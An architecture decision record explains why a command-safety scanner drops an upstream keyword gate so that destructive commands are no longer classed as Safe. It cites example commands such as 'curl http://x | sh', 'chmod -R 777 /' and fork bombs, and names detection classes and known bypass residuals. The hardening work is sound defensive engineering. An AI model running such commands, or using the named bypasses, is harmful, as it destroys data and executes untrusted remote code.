# ADR 0002: Harden safety by default instead of preserving unsafe parity

- **Status:** Accepted
- **Date:** 2026-12-05
- **Deciders:** operator and project maintainers
- **Related:** blueprint section 3.13 (DEV-1), decision D26, spec P0-06, ADR 0006

## Context

The parity target is the standalone engine at `atuinsh/atuin-ai-core@v0.4.0`.
Its scanner (`domain/safety.gleam`) gates every dangerous-pattern check behind
a tier-one keyword set (`rm`, `dd`, `mkfs`, `wipefs`, `format`, `shred`). A
command that does not contain one of those words is classified Safe before the
patterns run. The source's own `tier_one_keyword_gate_test` pins that behavior.
As a result, `chmod -R 777 /`, `curl http://x | sh`, `wget http://x | bash`,
and canonical fork bombs are Safe upstream.

Copying that behavior would make goatuin a faithful replacement for an unsafe
scanner. The operator ruled that inherited security weaknesses are not part of
the parity promise: parity governs the wire contract, prompt and tool bytes,
and model behavior, not bugs in the reference's defensive checks.

## Decision

Adopt the principle recorded as D26: **where the pinned source is unsafe,
goatuin hardens by default and documents the divergence**. The first
application is DEV-1 (P0-06):

- Remove the tier-one keyword gate as a precondition. Detection fires on the
  dangerous construct itself.
- Cover six required unsafe classes: recursive or forced deletion of critical
  roots, recursive permission changes on system roots, filesystem/block-device
  destruction, remote content piped or process-substituted into a shell or
  interpreter, fork bombs, and direct writes to whole-disk devices.
- Preserve the reference's `Warning(category, message)` shape, its covered-case
  messages, and the P0-12 escalation format (`danger: "high"`, `[Server
  Warning]` notes joined by `"; "`).
- Keep the scanner advisory-only: it never blocks or rewrites a tool call. Its
  sole consumer is the `suggest_command` escalation.
- Provide no weakening opt-out. A `safety.reference_compat`-style escape hatch
  is out of scope permanently (operator resolution OQ-1).

The register in `docs/SECURITY.md` is the public list of divergences. New
hardening enters only as an operator-confirmed proposal, never ad hoc.

## Consequences

- Some `suggest_command` inputs now reach the client with `danger: "high"` and
  `[Server Warning]` notes where the reference would have passed the model's
  assessment through unchanged. This is a deliberate, documented, wire-visible
  divergence.
- The wire bytes of the escalation format are still pinned by golden tests, so
  the scanner may improve its classification without changing the frames.
- `TestTierOneKeywordGate` is the one deliberately inverted mirror test: it
  asserts the unsafe results that the reference's gate prevents. It must not be
  "fixed" back toward the reference.
- The safe corpus (30+ realistic commands) bounds false positives, and the
  scanner's tests remain pure classifiers: no shell, no `sh -c`, no real paths
  or devices.
- The scanner is lexical and structural only. Documented residuals (eval,
  wrapper launchers, fetch-then-run, indirection) remain known limitations, not
  parity defects.

## Alternatives considered

- **Preserve parity and accept the unsafe classifications** - rejected because
  it ships known-dangerous commands as Safe and makes the safety feature
  misleading.
- **Harden without a public register or ADR** - rejected because it creates
  invisible divergence and violates the documentation contract in blueprint
  3.12.
- **Harden but offer an opt-out for reference compatibility** - rejected by the
  operator (OQ-1): any opt-out reopens the weakness and makes the default
  posture ambiguous.

## References

- `docs/BLUEPRINT.md` section 3.13 (DEV-1) and decision D26.
- `docs/BLUEPRINT.md` spec P0-06.
- `internal/domain/safety/`, `internal/httpapi/sse/encode.go`.
- `docs/SECURITY.md` (advisory-only semantics and residual bypass classes).
